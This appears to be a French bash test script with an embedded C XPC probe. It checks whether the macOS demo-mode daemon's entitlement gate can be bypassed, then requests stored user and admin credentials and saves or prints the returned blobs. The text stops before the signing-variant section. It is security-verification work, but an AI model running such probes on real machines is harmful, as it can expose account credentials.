#!/bin/bash
# msd_securityagent_test.sh - v1.0
# Test runtime du gate XPC de demod macOS (com.apple.mobilestoredemod).
#
# But : verifier dynamiquement, sur un Mac en mode demo (paquet
# com.apple.pkg.mobilestoredemo installe), les affirmations du rapport (section 9.9) :
#   - le controle d'entitlement (enabledemo) est-il contournable par un
#     identifiant de signature contenant com.apple.SecurityAgent(.Helper) ?
#   - quelles operations passent, lesquelles sont refusees au gate ?
#   - SaveCredentials est-il refuse au contournement ?
#   - GetUserCredentials / GetAdminCredentials renvoient-ils des donnees ?
#
# A executer depuis un Terminal non sandboxe, en utilisateur normal (pas sudo).
# Le script ne modifie aucun fichier systeme. La seule ecriture eventuelle
# (keychain custom via SaveCredentials) est testee SANS blob : d'apres
# l'analyse statique, saveItem:forKey: retourne false sans aucune ecriture et
# demod repond Acknowledged=false. Les operations mutantes
# (SetupUserVolume, UserHomeSnapshotRevert) ne sont executees qu'avec
# --allow-mutating (sinon elles sont marquees SKIP).
#
# Compatible bash 3.2 (macOS). Duree indicative : 3 a 5 minutes sans
# --allow-mutating.

SCRIPT_VERSION="1.0"

MODE="run"                 # run | preflight
ALLOW_MUTATING=0
NO_LOGS=0
REVEAL=0
KEEP=0
OP_FILTER=""
TIMEOUT_OVERRIDE=0
WORKDIR=""

ALL_OPS="GetUserCredentials GetAdminCredentials SaveCredentials SetupUserVolume UserHomeSnapshotRevert"
LOG_PREDICATE='process == "demod"'
LOG_WINDOW_SEC=2           # fenetre [t_start, t_start+2s] ; pause de 2.2s entre cas

PF_CRIT=0; PF_FAIL=0; PF_WARN=0
LOGS_ENABLED=0
PROBE_OK=0

# Variantes (remplies par add_variant)
V_NAME=(); V_ID=(); V_ENT=(); V_STATUS=(); V_SELFID=(); V_SELFENT=(); V_CS=()

# Resultats (remplis par record_result)
R_NUM=(); R_VARIANT=(); R_OP=(); R_EXPECT=(); R_OBSERVED=(); R_VERDICT=(); R_NOTE=()
N_CONFORME=0; N_ECART=0; N_INDET=0; N_ERROR=0; N_SKIP=0

usage() {
    cat <<'EOF'
Usage : msd_securityagent_test.sh [options]

Options :
  --preflight-only   afficher seulement le preflight (etat du Mac, paquet,
                     service launchd, keychain, ProductName, logs) puis quitter
  --allow-mutating   autoriser l'envoi de SetupUserVolume et
                     UserHomeSnapshotRevert (operations mutantes : peuvent
                     declencher le setup/revert du volume home demo)
  --op LISTE         limiter aux operations de LISTE (separees par des
                     virgules) parmi : GetUserCredentials, GetAdminCredentials,
                     SaveCredentials, SetupUserVolume, UserHomeSnapshotRevert
  --timeout SEC      forcer le timeout de chaque requete (defaut : 5s lectures,
                     10s SaveCredentials, 30s SetupUserVolume, 60s revert)
  --no-logs          ne pas interroger `log show` (classification limitee aux
                     replies XPC ; moins fiable)
  --reveal           afficher en clair le contenu des blobs de credentials
                     renvoyes (masques par defaut)
  --keep             conserver le repertoire de travail (logs, binaires signes,
                     blobs) ; par defaut il est supprime en fin d'execution
  -h, --help         cet ecran

Codes de sortie : 0 OK ; 1 usage ; 2 preflight critique ; 3 ecart(s) avec
l'analyse statique ; 4 erreur(s) d'execution (service injoignable, binaire tue
par AMFI, etc.).

Le script n'utilise que des binaires ad-hoc compiles localement (clang) et
n'ecrit rien hors de son repertoire temporaire (mode 700).
EOF
}

die() { printf 'ERREUR: %s\n' "$*" >&2; exit 1; }
hr() { printf '%s\n' "--------------------------------------------------------------------------------"; }
section() { hr; printf '%s\n' "$*"; hr; }
say() { printf '%s\n' "$*"; }

while [ $# -gt 0 ]; do
    case "$1" in
        --preflight-only) MODE="preflight" ;;
        --allow-mutating) ALLOW_MUTATING=1 ;;
        --no-logs) NO_LOGS=1 ;;
        --reveal) REVEAL=1 ;;
        --keep) KEEP=1 ;;
        --op)
            [ $# -ge 2 ] || die "--op attend une liste d'operations"
            shift; OP_FILTER="$1" ;;
        --timeout)
            [ $# -ge 2 ] || die "--timeout attend un nombre de secondes"
            shift; TIMEOUT_OVERRIDE="$1"
            case "$TIMEOUT_OVERRIDE" in
                ''|*[!0-9]*) die "--timeout doit etre un entier positif" ;;
            esac
            [ "$TIMEOUT_OVERRIDE" -gt 0 ] || die "--timeout doit etre > 0" ;;
        -h|--help) usage; exit 0 ;;
        *) usage >&2; die "option inconnue : $1" ;;
    esac
    shift
done

# Validation du filtre --op
if [ -n "$OP_FILTER" ]; then
    _rest="$OP_FILTER,"
    while [ -n "$_rest" ]; do
        _one="${_rest%%,*}"
        _rest="${_rest#*,}"
        [ -n "$_one" ] || continue
        case " $ALL_OPS " in
            *" $_one "*) ;;
            *) die "operation inconnue dans --op : $_one" ;;
        esac
    done
fi

WORKDIR="$(mktemp -d "${TMPDIR:-/tmp}/msd_sa_test.XXXXXX")" || die "mktemp -d a echoue"
chmod 700 "$WORKDIR" 2>/dev/null
mkdir -p "$WORKDIR/bin" "$WORKDIR/ents" "$WORKDIR/logs" "$WORKDIR/blobs" "$WORKDIR/out"

cleanup() {
    if [ -n "$WORKDIR" ] && [ -d "$WORKDIR" ]; then
        if [ "$KEEP" -eq 1 ]; then
            printf '\n[--keep] repertoire de travail conserve : %s\n' "$WORKDIR"
        else
            rm -rf "$WORKDIR"
        fi
    fi
}
trap cleanup EXIT INT TERM

pf_ok()   { printf '  [ OK ]   %s\n' "$*"; }
pf_info() { printf '  [INFO]   %s\n' "$*"; }
pf_warn() { printf '  [WARN]   %s\n' "$*"; PF_WARN=$((PF_WARN + 1)); }
pf_fail() { printf '  [FAIL]   %s\n' "$*"; PF_FAIL=$((PF_FAIL + 1)); }
pf_crit() { printf '  [CRIT]   %s\n' "$*"; PF_CRIT=$((PF_CRIT + 1)); }

section "0. PREFLIGHT - systeme et outils"
say "date        : $(date '+%Y-%m-%d %H:%M:%S %Z')"
say "uname       : $(uname -a)"
if command -v sw_vers >/dev/null 2>&1; then
    say "sw_vers     : $(sw_vers -productName) $(sw_vers -productVersion) (build $(sw_vers -buildVersion))"
else
    say "sw_vers     : absent"
fi
say "utilisateur : $(id)"
say "repertoire  : $WORKDIR"

if [ "$(uname -s)" != "Darwin" ]; then
    pf_crit "ce script doit etre execute sur macOS (systeme detecte : $(uname -s))"
fi

for _tool in clang codesign plutil pkgutil launchctl log pgrep ps grep sed awk date mktemp; do
    if command -v "$_tool" >/dev/null 2>&1; then
        pf_ok "outil present : $_tool ($(command -v "$_tool"))"
    else
        case "$_tool" in
            clang|codesign|plutil) pf_crit "outil requis absent : $_tool" ;;
            *) pf_warn "outil absent : $_tool (certaines verifications seront ignorees)" ;;
        esac
    fi
done

if command -v csrutil >/dev/null 2>&1; then
    _csr="$(csrutil status 2>&1 | head -1)"
    pf_info "SIP : $_csr"
else
    pf_info "csrutil absent (SIP non verifiee)"
fi

if [ "$REVEAL" -eq 1 ]; then
    say ""
    say "ATTENTION : --reveal actif - les blobs de credentials renvoyes seront affiches en clair."
fi

# ---------------------------------------------------------------------------
# Probe C embarque (XPC + SecTask + MobileGestalt)
# ---------------------------------------------------------------------------
if [ -f /usr/bin/clang ] || command -v clang >/dev/null 2>&1; then
    section "1. Compilation du probe XPC/SecTask"
    cat > "$WORKDIR/probe.c" <<'PROBE_EOF'
/* probe.c - probe XPC/SecTask pour msd_securityagent_test.sh
 * Modes :
 *   --self-id
 *   --mg
 *   --send <op> [--timeout <sec>] [--blob-dir <dir>]
 *                [--cred-blob <file> --cred-type user|admin]
 * Sortie : lignes "SELF_*", "MG ...", "STATUS reply|no_reply|xpc_error ...",
 *          "KEY <nom> <type> <valeur>", "BLOB <key> <chemin>".
 * Codes retour --send : 0 reply, 2 pas de reply (timeout), 3 erreur XPC,
 *                       4 erreur de setup, 1 usage.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <dlfcn.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <CoreFoundation/CoreFoundation.h>
#include <xpc/xpc.h>
#include <dispatch/dispatch.h>

/* API SecTask : prototypes declares directement pour rester compatible
 * avec tous les SDK macOS (pas d'inclusion de <Security/SecTask.h>). */
typedef struct __SecTask *SecTaskRef;
extern SecTaskRef SecTaskCreateFromSelf(CFAllocatorRef allocator);
extern CFTypeRef SecTaskCopySigningIdentifier(SecTaskRef task, CFErrorRef *error);
extern CFTypeRef SecTaskCopyValueForEntitlement(SecTaskRef task, CFStringRef entitlement, CFErrorRef *error);
extern int csops(pid_t pid, unsigned int ops, void *useraddr, size_t usersize);

static char *cf_to_c(CFStringRef s)
{
    if (!s) return NULL;
    CFIndex max = CFStringGetMaximumSizeForEncoding(CFStringGetLength(s), kCFStringEncodingUTF8) + 1;
    if (max <= 0) return NULL;
    char *buf = (char *)malloc((size_t)max);
    if (!buf) return NULL;
    if (!CFStringGetCString(s, buf, max, kCFStringEncodingUTF8)) {
        free(buf);
        return NULL;
    }
    return buf;
}

static void print_ent(SecTaskRef task, const char *key)
{
    CFStringRef k = CFStringCreateWithCString(kCFAllocatorDefault, key, kCFStringEncodingUTF8);
    if (!k) return;
    CFErrorRef err = NULL;
    CFTypeRef v = SecTaskCopyValueForEntitlement(task, k, &err);
    if (!v) {
        printf("SELF_ENT %s absent\n", key);
        if (err) CFRelease(err);
        CFRelease(k);
        return;
    }
    CFTypeID t = CFGetTypeID(v);
    if (t == CFBooleanGetTypeID()) {
        printf("SELF_ENT %s bool %s\n", key, CFBooleanGetValue((CFBooleanRef)v) ? "true" : "false");
    } else if (t == CFStringGetTypeID()) {
        char *s = cf_to_c((CFStringRef)v);
        printf("SELF_ENT %s string %s\n", key, s ? s : "(null)");
        free(s);
    } else if (t == CFArrayGetTypeID()) {
        CFArrayRef a = (CFArrayRef)v;
        CFIndex i, n = CFArrayGetCount(a);
        printf("SELF_ENT %s array [", key);
        for (i = 0; i < n; i++) {
            CFTypeRef e = CFArrayGetValueAtIndex(a, i);
            if (e && CFGetTypeID(e) == CFStringGetTypeID()) {
                char *s = cf_to_c((CFStringRef)e);
                printf("%s%s", i ? "," : "", s ? s : "?");
                free(s);
            } else {
                printf("%s?", i ? "," : "");
            }
        }
        printf("]\n");
    } else {
        CFStringRef d = CFCopyDescription(v);
        char *s = cf_to_c(d);
        printf("SELF_ENT %s other %s\n", key, s ? s : "?");
        free(s);
        if (d) CFRelease(d);
    }
    CFRelease(v);
    CFRelease(k);
}

static int cmd_self_id(void)
{
    SecTaskRef task = SecTaskCreateFromSelf(kCFAllocatorDefault);
    if (!task) {
        printf("SELF_IDENTIFIER (null) error=SecTaskCreateFromSelf_failed\n");
        return 1;
    }
    CFErrorRef err = NULL;
    CFTypeRef ident = SecTaskCopySigningIdentifier(task, &err);
    if (ident && CFGetTypeID(ident) == CFStringGetTypeID()) {
        char *s = cf_to_c((CFStringRef)ident);
        printf("SELF_IDENTIFIER %s\n", s ? s : "(null)");
        free(s);
    } else {
        printf("SELF_IDENTIFIER (null)\n");
    }
    if (err) {
        CFStringRef d = CFErrorCopyDescription(err);
        char *s = cf_to_c(d);
        printf("SELF_IDENTIFIER_ERROR %s\n", s ? s : "?");
        free(s);
        if (d) CFRelease(d);
        CFRelease(err);
    }
    if (ident) CFRelease(ident);

    print_ent(task, "com.apple.private.mobilestoredemo.enabledemo");
    print_ent(task, "com.apple.security.app-sandbox");
    print_ent(task, "com.apple.security.get-task-allow");
    CFRelease(task);

    uint32_t flags = 0;
    if (csops(getpid(), 0, &flags, sizeof(flags)) == 0) {
        struct { uint32_t bit; const char *name; } names[] = {
            {0x00000001u, "CS_VALID"}, {0x00000002u, "CS_ADHOC"},
            {0x00000004u, "CS_GET_TASK_ALLOW"}, {0x00000008u, "CS_INSTALLER"},
            {0x00000100u, "CS_HARD"}, {0x00000200u, "CS_KILL"},
            {0x00000800u, "CS_RESTRICT"}, {0x00001000u, "CS_ENFORCEMENT"},
            {0x00002000u, "CS_REQUIRE_LV"}, {0x00004000u, "CS_ENTITLEMENTS_VALIDATED"},
            {0x00010000u, "CS_RUNTIME"}, {0x00020000u, "CS_LINKER_SIGNED"},
            {0x00100000u, "CS_EXEC_SET_HARD"}, {0x00200000u, "CS_EXEC_SET_KILL"},
            {0x01000000u, "CS_KILLED"}, {0x02000000u, "CS_DYLD_PLATFORM"},
            {0x04000000u, "CS_PLATFORM_BINARY"}, {0x08000000u, "CS_PLATFORM_PATH"},
            {0x10000000u, "CS_DEBUGGED"}, {0x20000000u, "CS_SIGNED"},
            {0x40000000u, "CS_DEV_CODE"}
        };
        char buf[512];
        size_t i, n = sizeof(names) / sizeof(names[0]);
        buf[0] = '\0';
        for (i = 0; i < n; i++) {
            if (flags & names[i].bit) {
                if (buf[0]) strncat(buf, ",", sizeof(buf) - strlen(buf) - 1);
                strncat(buf, names[i].name, sizeof(buf) - strlen(buf) - 1);
            }
        }
        printf("CS_FLAGS 0x%08x %s\n", flags, buf[0] ? buf : "(none)");
    } else {
        printf("CS_FLAGS unavailable\n");
    }
    return 0;
}

static CFStringRef copy_product_name(void)
{
    void *h = dlopen("/usr/lib/libMobileGestalt.dylib", RTLD_LAZY | RTLD_LOCAL);
    if (!h) h = dlopen("/System/Library/PrivateFrameworks/MobileGestalt.framework/MobileGestalt", RTLD_LAZY | RTLD_LOCAL);
    if (!h) return NULL;
    typedef CFTypeRef (*mg_fn)(CFStringRef);
    mg_fn mg = (mg_fn)dlsym(h, "MGCopyAnswer");
    if (!mg) return NULL;
    CFTypeRef v = mg(CFSTR("ProductName"));
    if (v && CFGetTypeID(v) == CFStringGetTypeID()) return (CFStringRef)v;
    if (v) CFRelease(v);
    return NULL;
}

static int cmd_mg(void)
{
    CFStringRef pn = copy_product_name();
    if (!pn) {
        printf("MG ProductName (unavailable)\n");
        return 1;
    }
    char *s = cf_to_c(pn);
    printf("MG ProductName %s\n", s ? s : "(null)");
    free(s);
    CFRelease(pn);
    return 0;
}
#include <stdbool.h>

static char g_err[512];
static int g_got_reply = 0;
static int g_saw_error = 0;
static xpc_object_t g_reply = NULL;

static void dump_reply(xpc_object_t reply, const char *blob_dir)
{
    xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t val) {
        xpc_type_t t = xpc_get_type(val);
        if (t == XPC_TYPE_BOOL) {
            printf("KEY %s bool %s\n", key, xpc_bool_get_value(val) ? "true" : "false");
        } else if (t == XPC_TYPE_STRING) {
            printf("KEY %s string %s\n", key, xpc_string_get_string_ptr(val));
        } else if (t == XPC_TYPE_DATA) {
            size_t len = xpc_data_get_length(val);
            const void *ptr = xpc_data_get_bytes_ptr(val);
            printf("KEY %s data %zu\n", key, len);
            if (blob_dir && (strcmp(key, "UserCredentials") == 0 || strcmp(key, "AdminCredentials") == 0)) {
                char path[1024];
                snprintf(path, sizeof(path), "%s/%s.plist", blob_dir, key);
                FILE *f = fopen(path, "wb");
                if (f) {
                    if (len > 0 && ptr) fwrite(ptr, 1, len, f);
                    fclose(f);
                    printf("BLOB %s %s\n", key, path);
                } else {
                    printf("BLOB_ERROR %s %s\n", key, path);
                }
            }
        } else if (t == XPC_TYPE_INT64) {
            printf("KEY %s int64 %lld\n", key, (long long)xpc_int64_get_value(val));
        } else if (t == XPC_TYPE_UINT64) {
            printf("KEY %s uint64 %llu\n", key, (unsigned long long)xpc_uint64_get_value(val));
        } else if (t == XPC_TYPE_DOUBLE) {
            printf("KEY %s double %g\n", key, xpc_double_get_value(val));
        } else {
            char *desc = xpc_copy_description(val);
            printf("KEY %s other %s\n", key, desc ? desc : "(unprintable)");
            free(desc);
        }
        return true;
    });
}

static void *read_file(const char *path, size_t *out_len)
{
    FILE *f = fopen(path, "rb");
    if (!f) return NULL;
    if (fseek(f, 0, SEEK_END) != 0) { fclose(f); return NULL; }
    long sz = ftell(f);
    if (sz < 0) { fclose(f); return NULL; }
    rewind(f);
    void *buf = malloc(sz > 0 ? (size_t)sz : 1);
    if (!buf) { fclose(f); return NULL; }
    size_t n = fread(buf, 1, (size_t)sz, f);
    fclose(f);
    *out_len = n;
    return buf;
}

static void probe_usage(void)
{
    fprintf(stderr,
        "usage: probe --self-id | --mg | --send <op> [--timeout <sec>] [--blob-dir <dir>]\n"
        "             [--cred-blob <file> --cred-type user|admin]\n");
}

static int cmd_send(const char *op, long timeout_sec, const char *blob_dir,
                    const char *cred_blob_path, const char *cred_type)
{
    if (timeout_sec <= 0) timeout_sec = 5;
    g_err[0] = '\0';

    dispatch_queue_t q = dispatch_queue_create("msd.probe.xpc", DISPATCH_QUEUE_SERIAL);
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    xpc_connection_t conn = xpc_connection_create_mach_service("com.apple.mobilestoredemod", q, 0);
    if (!conn) {
        printf("STATUS setup_error cannot_create_connection\n");
        return 4;
    }

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {
        if (xpc_get_type(event) == XPC_TYPE_ERROR) {
            const char *d = xpc_dictionary_get_string(event, XPC_ERROR_KEY_DESCRIPTION);
            if (!g_saw_error) snprintf(g_err, sizeof(g_err), "%s", d ? d : "XPC error");
            g_saw_error = 1;
            if (event == XPC_ERROR_CONNECTION_INVALID && !g_got_reply) {
                dispatch_semaphore_signal(sem);
            }
        }
    });
    xpc_connection_resume(conn);

    xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_string(msg, "RequestOperation", op);

    if (cred_blob_path) {
        size_t len = 0;
        void *buf = read_file(cred_blob_path, &len);
        if (!buf) {
            printf("STATUS setup_error cannot_read_cred_blob %s\n", cred_blob_path);
            return 4;
        }
        xpc_dictionary_set_data(msg, "CredentialBlob", buf, len);
        free(buf);
    }
    if (cred_type) {
        const char *ct = (strcmp(cred_type, "admin") == 0)
            ? "com.apple.mobilestoredemo.keychainAdminCredID"
            : "com.apple.mobilestoredemo.keychainUserCredID";
        xpc_dictionary_set_string(msg, "TypeOfCredentials", ct);
    }

    xpc_connection_send_message_with_reply(conn, msg, q, ^(xpc_object_t reply) {
        if (reply && xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
            if (!g_got_reply) {
                g_reply = xpc_retain(reply);
                g_got_reply = 1;
            }
            dispatch_semaphore_signal(sem);
        } else if (reply && xpc_get_type(reply) == XPC_TYPE_ERROR) {
            const char *d = xpc_dictionary_get_string(reply, XPC_ERROR_KEY_DESCRIPTION);
            if (!g_saw_error) snprintf(g_err, sizeof(g_err), "%s", d ? d : "XPC reply error");
            g_saw_error = 1;
            dispatch_semaphore_signal(sem);
        } else {
            dispatch_semaphore_signal(sem);
        }
    });

    long w = dispatch_semaphore_wait(sem,
        dispatch_time(DISPATCH_TIME_NOW, (int64_t)timeout_sec * 1000000000LL));

    int rc;
    if (w == 0 && g_got_reply) {
        printf("STATUS reply\n");
        dump_reply(g_reply, blob_dir);
        rc = 0;
    } else if (g_saw_error) {
        printf("STATUS xpc_error %s\n", g_err[0] ? g_err : "unknown");
        rc = 3;
    } else {
        printf("STATUS no_reply timeout=%lds\n", timeout_sec);
        rc = 2;
    }
    if (g_reply) xpc_release(g_reply);
    xpc_connection_cancel(conn);
    return rc;
}

int main(int argc, char **argv)
{
    int do_self = 0, do_mg = 0, do_send = 0;
    int i;
    const char *op = NULL, *blob_dir = NULL, *cred_blob = NULL, *cred_type = NULL;
    long timeout = 5;

    if (argc < 2) { probe_usage(); return 1; }
    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--self-id") == 0) {
            do_self = 1;
        } else if (strcmp(argv[i], "--mg") == 0) {
            do_mg = 1;
        } else if (strcmp(argv[i], "--send") == 0 && i + 1 < argc) {
            do_send = 1; op = argv[++i];
        } else if (strcmp(argv[i], "--timeout") == 0 && i + 1 < argc) {
            timeout = strtol(argv[++i], NULL, 10);
        } else if (strcmp(argv[i], "--blob-dir") == 0 && i + 1 < argc) {
            blob_dir = argv[++i];
        } else if (strcmp(argv[i], "--cred-blob") == 0 && i + 1 < argc) {
            cred_blob = argv[++i];
        } else if (strcmp(argv[i], "--cred-type") == 0 && i + 1 < argc) {
            cred_type = argv[++i];
        } else {
            fprintf(stderr, "probe: argument inconnu ou incomplet : %s\n", argv[i]);
            probe_usage();
            return 1;
        }
    }
    if (do_self) return cmd_self_id();
    if (do_mg) return cmd_mg();
    if (do_send) {
        if (!op) { probe_usage(); return 1; }
        return cmd_send(op, timeout, blob_dir, cred_blob, cred_type);
    }
    probe_usage();
    return 1;
}
PROBE_EOF

    if clang -Wall -Wextra -O2 -fblocks -o "$WORKDIR/probe" "$WORKDIR/probe.c" \
            -framework Security -framework CoreFoundation \
            > "$WORKDIR/out/clang.out" 2> "$WORKDIR/out/clang.err"; then
        PROBE_OK=1
        pf_ok "probe compile : $WORKDIR/probe"
    else
        PROBE_OK=0
        pf_crit "compilation du probe impossible :"
        sed 's/^/      /' "$WORKDIR/out/clang.err" | head -30
    fi
fi

if [ "$PROBE_OK" -eq 1 ]; then
    "$WORKDIR/probe" --self-id > "$WORKDIR/out/selfid_orig.txt" 2>&1
    _orig_rc=$?
    say "--- probe non resigne (sortie clang) : --self-id (rc=$_orig_rc)"
    sed 's/^/  /' "$WORKDIR/out/selfid_orig.txt" | head -12
fi

section "2. PREFLIGHT - paquet MobileStoreDemo (mode demo)"
if pkgutil --pkg-info com.apple.pkg.mobilestoredemo > "$WORKDIR/out/pkg.txt" 2>&1; then
    sed 's/^/  /' "$WORKDIR/out/pkg.txt"
    pf_ok "paquet com.apple.pkg.mobilestoredemo installe"
else
    sed 's/^/  /' "$WORKDIR/out/pkg.txt" | head -5
    pf_crit "paquet com.apple.pkg.mobilestoredemo absent ou illisible (Mac hors mode demo ?)"
fi

for _f in /Library/Apple/usr/libexec/demod /Library/Apple/System/Library/LaunchDaemons/com.apple.mobilestoredemod.plist; do
    if [ -e "$_f" ]; then pf_ok "present : $_f"; else pf_crit "fichier requis absent : $_f"; fi
done
for _f in \
    /Library/Apple/usr/libexec/demod_helper \
    /Library/Apple/System/Library/PrivateFrameworks/MobileStoreDemoKit.framework \
    /Library/Apple/System/Library/CoreServices/StoreDemoAgent.app \
    /Library/Security/SecurityAgentPlugins/StoreDemoSecurityPlugin.bundle \
    /Library/Apple/System/Library/LaunchDaemons/com.apple.mobilestoredemo.updater.plist \
    /Library/Apple/System/Library/LaunchAgents/com.apple.StoreDemoAgent.plist \
    /Library/Apple/System/Library/LaunchAgents/com.apple.MSDAquaSessionHelper.plist
do
    if [ -e "$_f" ]; then pf_ok "present : $_f"; else pf_warn "absent : $_f"; fi
done

section "3. PREFLIGHT - launchd et processus demod"
DPLIST="/Library/Apple/System/Library/LaunchDaemons/com.apple.mobilestoredemod.plist"
if [ -r "$DPLIST" ]; then
    say "--- plutil -p $DPLIST"
    plutil -p "$DPLIST" 2>&1 | sed 's/^/  /' | head -40
    if plutil -p "$DPLIST" 2>/dev/null | grep -Fq '"com.apple.mobilestoredemod"'; then
        pf_ok "le plist declare le service Mach com.apple.mobilestoredemod"
    else
        pf_fail "le plist ne declare pas com.apple.mobilestoredemod"
    fi
    if plutil -p "$DPLIST" 2>/dev/null | grep -Fq '"UserName" => "_demod"'; then
        pf_ok "UserName = _demod (daemon non root)"
    else
        pf_warn "UserName _demod non retrouve dans le plist"
    fi
else
    pf_fail "plist launchd illisible : $DPLIST"
fi

if launchctl print system/com.apple.mobilestoredemod > "$WORKDIR/out/launchctl_print.txt" 2>&1; then
    grep -E 'state =|program =|path =|type =|active count|last exit code|mach =|com\.apple\.mobilestoredemod' \
        "$WORKDIR/out/launchctl_print.txt" | sed 's/^[[:space:]]*/  /' | head -20
    pf_ok "service launchd system/com.apple.mobilestoredemod charge"
else
    sed 's/^/  /' "$WORKDIR/out/launchctl_print.txt" | head -5
    pf_crit "service launchd system/com.apple.mobilestoredemod introuvable ou non charge"
fi

if launchctl print-disabled system > "$WORKDIR/out/launchctl_disabled.txt" 2>&1; then
    _dis="$(grep -i 'mobilestoredemo' "$WORKDIR/out/launchctl_disabled.txt" | head -5)"
    if [ -n "$_dis" ]; then
        say "  print-disabled : $_dis"
        case "$_dis" in
            *true*) pf_warn "un service mobilestoredemo est marque desactive dans launchd" ;;
        esac
    else
        pf_info "aucune surcharge disabled pour mobilestoredemo"
    fi
else
    pf_info "launchctl print-disabled indisponible (sans importance)"
fi

_pids="$(pgrep -x demod 2>/dev/null | tr '\n' ' ')"
if [ -z "$_pids" ]; then
    _pids="$(pgrep -f '/Library/Apple/usr/libexec/demod' 2>/dev/null | tr '\n' ' ')"
fi
if [ -n "$_pids" ]; then
    for _p in $_pids; do
        say "  processus demod : $(ps -o user=,pid=,comm= -p "$_p" 2>/dev/null | sed 's/^[[:space:]]*//')"
    done
    pf_ok "processus demod en cours"
else
    pf_warn "aucun processus demod en cours (service peut-etre a la demande ; le probe le reveillera)"
fi

DEMOD="/Library/Apple/usr/libexec/demod"
if [ -x "$DEMOD" ]; then
    say "--- codesign -dvvv $DEMOD"
    codesign -dvvv "$DEMOD" > "$WORKDIR/out/demod_codesign.txt" 2>&1
    grep -E '^(Identifier|Format|CodeDirectory|Signature|TeamIdentifier|Authority|Flags|CDHash|Executable)' \
        "$WORKDIR/out/demod_codesign.txt" | sed 's/^/  /' | head -12
    _ident="$(grep -m1 '^Identifier=' "$WORKDIR/out/demod_codesign.txt" | cut -d= -f2-)"
    pf_info "identifiant de signature de demod : ${_ident:-inconnu}"
    codesign -d --entitlements :- "$DEMOD" > "$WORKDIR/out/demod_ents.xml" 2>/dev/null
    if grep -q 'app-sandbox' "$WORKDIR/out/demod_ents.xml" 2>/dev/null; then
        pf_warn "app-sandbox present dans les entitlements de demod"
    else
        pf_ok "pas d'entitlement app-sandbox sur demod"
    fi
    if [ -s "$WORKDIR/out/demod_ents.xml" ]; then
        say "  entitlements demod (extrait) :"
        grep -o '<key>[^<]*</key>' "$WORKDIR/out/demod_ents.xml" | sed 's/<[^>]*>//g' | sort -u | sed 's/^/    /' | head -15
    fi
fi

section "4. PREFLIGHT - keychain custom et MobileGestalt"
KC_VOL="/private/var/mnt/com.apple.mobilestoredemo.storage"
KC_DIR="$KC_VOL/com.apple.mobilestoredemo.blob"
KC="$KC_DIR/MSDCustomKeychain.keychain"
_mnt="$(mount | grep -i 'mobilestoredemo' | head -3)"
if [ -n "$_mnt" ]; then
    say "  mount : $_mnt"
    pf_ok "volume mobilestoredemo monte"
else
    pf_warn "volume mobilestoredemo non monte ou non visible : $KC_VOL"
fi
ls -ld "$KC_VOL" "$KC_DIR" 2>&1 | sed 's/^/  /'
ls -l "$KC" 2>&1 | sed 's/^/  /'
if [ -e "$KC" ]; then
    pf_ok "fichier keychain custom present"
else
    pf_warn "keychain custom absente : GetUserCredentials/GetAdminCredentials ne pourront pas renvoyer d'items (logs Failed to retrieve ...)"
fi
say "  (le script n'ouvre ni ne modifie pas le keychain custom)"

if [ "$PROBE_OK" -eq 1 ]; then
    _mg="$("$WORKDIR/probe" --mg 2>&1)"
    say "  MobileGestalt : $_mg"
    case "$_mg" in
        "MG ProductName macOS") pf_ok "ProductName = macOS (branche MSDPlatform::macOS active)" ;;
        "MG ProductName (unavailable)"*) pf_warn "ProductName indisponible (le comportement des variantes SecurityAgent tranchera)" ;;
        *) pf_fail "ProductName = '${_mg#MG ProductName }' (attendu 'macOS' : l'override SecurityAgent pourrait ne pas s'appliquer)" ;;
    esac
fi

section "5. PREFLIGHT - acces aux logs unifies"
if [ "$NO_LOGS" -eq 1 ]; then
    LOGS_ENABLED=0
    pf_info "logs desactives (--no-logs) : classification limitee aux replies XPC"
elif log show --last 1m --predicate "$LOG_PREDICATE" --info --debug --style compact \
        > "$WORKDIR/out/log_probe.out" 2> "$WORKDIR/out/log_probe.err"; then
    LOGS_ENABLED=1
    pf_ok "log show accessible (echantillon demod sur 1 min : $(wc -l < "$WORKDIR/out/log_probe.out" | tr -d ' ') lignes)"
else
    LOGS_ENABLED=0
    pf_warn "log show a echoue : $(head -1 "$WORKDIR/out/log_probe.err")"
    pf_warn "sans acces aux logs, relancer depuis un compte admin (ou avec sudo) ameliore la classification"
fi

section "PREFLIGHT - bilan"
say "critiques=$PF_CRIT echecs=$PF_FAIL avertissements=$PF_WARN"
if [ "$MODE" = "preflight" ]; then
    if [ "$PF_CRIT" -gt 0 ]; then exit 2; fi
    exit 0
fi
if [ "$PF_CRIT" -gt 0 ]; then
    say ""
    say "Preflight critique en echec : les tests runtime ne seraient pas interpretables."
    say "Corriger les points [CRIT] ci-dessus puis relancer (--preflight-only pour le detail)."
    exit 2
fi
if [ "$PROBE_OK" -ne 1 ]; then
    say "Probe non compile : arret."
    exit 2
fi
section "6. VARIANTES - binaires signes ad-hoc"

gen_ent() {
    {
        printf '%s\n' '<?xml version="1.0" encoding="UTF-8"?>'
        printf '%s\n' '<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">'
        printf '%s\n' '<plist version="1.0">' '<dict>'
        printf '%s\n' '  <key>com.apple.private.mobilestoredemo.enabledemo</key>'
        case "$1" in
            false)     printf '%s\n' '  <false/>' ;;
            true)      printf '%s\n' '  <true/>' ;;
            manage)    printf '%s\n' '  <array><string>Manage</string></array>' ;;
            userkc)    printf '%s\n' '  <array><string>UserKeychainAccess</string></array>' ;;
            secplugin) printf '%s\n' '  <array><string>SecurityPlugin</string></array>' ;;
            keychain)  printf '%s\n' '  <array><string>KeychainAccess</string></array>' ;;
            *) return 1 ;;
        esac
        printf '%s\n' '</dict>' '</plist>'
    } > "$2"
}

ent_label() {
    case "$1" in
        none)      echo "aucun" ;;
        false)     echo "false" ;;
        true)      echo "true" ;;
        manage)    echo "[Manage]" ;;
        userkc)    echo "[UserKeychainAccess]" ;;
        secplugin) echo "[SecurityPlugin]" ;;
        keychain)  echo "[KeychainAccess]" ;;
        *)         echo "$1" ;;
    esac
}

add_variant() {
